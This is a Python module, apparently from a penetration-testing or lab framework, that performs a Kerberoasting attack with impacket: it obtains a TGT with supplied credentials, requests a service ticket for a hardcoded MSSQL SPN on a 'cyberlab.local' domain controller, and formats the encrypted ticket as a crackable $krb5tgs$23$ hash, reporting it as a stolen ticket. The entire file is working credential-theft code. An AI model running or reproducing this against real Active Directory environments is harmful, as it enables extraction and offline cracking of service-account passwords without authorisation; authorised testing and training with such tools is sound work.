from modules.interface import IAttackModule
from typing import List, Dict, Any
from impacket.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS
from impacket.krb5 import constants
from impacket.krb5.types import Principal
from impacket.krb5.asn1 import TGS_REP
from pyasn1.codec.der import decoder

class KerberoastAttacker(IAttackModule):
    """
    Module to Perform Kerberoasting Attack.
    Fix: Decodes the raw bytes returned by getKerberosTGS into a usable ASN.1 object.
    """

    def get_name(self) -> str:
        return "Kerberoasting Attack (TGS Request)"

    def get_description(self) -> str:
        return "Requests a TGS for a specific SPN and extracts the hash."

    def run(self, target_ip: str, domain: str, username: str = None, password: str = None) -> List[Dict[str, Any]]:
        findings = []
        # Target SPN (Detected by scanner)
        target_spn = "MSSQLSvc/dc01.cyberlab.local:1433"
        
        print(f"    [*] DEBUG: Requesting TGS for: {target_spn}...")

        try:
            # --- Step 1: Get TGT ---
            clientName = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
            tgt, cipher, oldSessionKey, sessionKey = getKerberosTGT(
                clientName, password, domain, None, None, kdcHost=target_ip, requestPAC=True
            )
            
            # --- Step 2: Get TGS (Raw Bytes) ---
            serverName = Principal(target_spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
            tgs_bytes, cipher, oldSessionKey, sessionKey = getKerberosTGS(
                serverName, domain, target_ip, tgt, cipher, sessionKey
            )

            # --- Step 3: DECODE BYTES TO OBJECT (The Fix) ---
            # We unwrap the bytes using the TGS_REP template
            tgs = decoder.decode(tgs_bytes, asn1Spec=TGS_REP())[0]

            # --- Step 4: Extract Hash ---
            ticket = tgs['ticket']
            hex_cipher = ticket['enc-part']['cipher'].asOctets().hex()
            
            # Format: 3user*
            checksum = hex_cipher[:32]
            enc_data = hex_cipher[32:]
            
            full_hash = f"$krb5tgs$23$*{username}${domain}${target_spn}*${checksum}${enc_data}"
            
            findings.append({
                "type": "tgs_hash_extracted",
                "status": "SUCCESS",
                "target_spn": target_spn,
                "description": "Successfully stole TGS Ticket (Kerberoasting)!",
                "full_hash": full_hash 
            })

        except Exception as e:
            findings.append({
                "type": "error",
                "status": "ERROR",
                "description": f"Kerberoast Failed: {str(e)}"
            })

        return findings
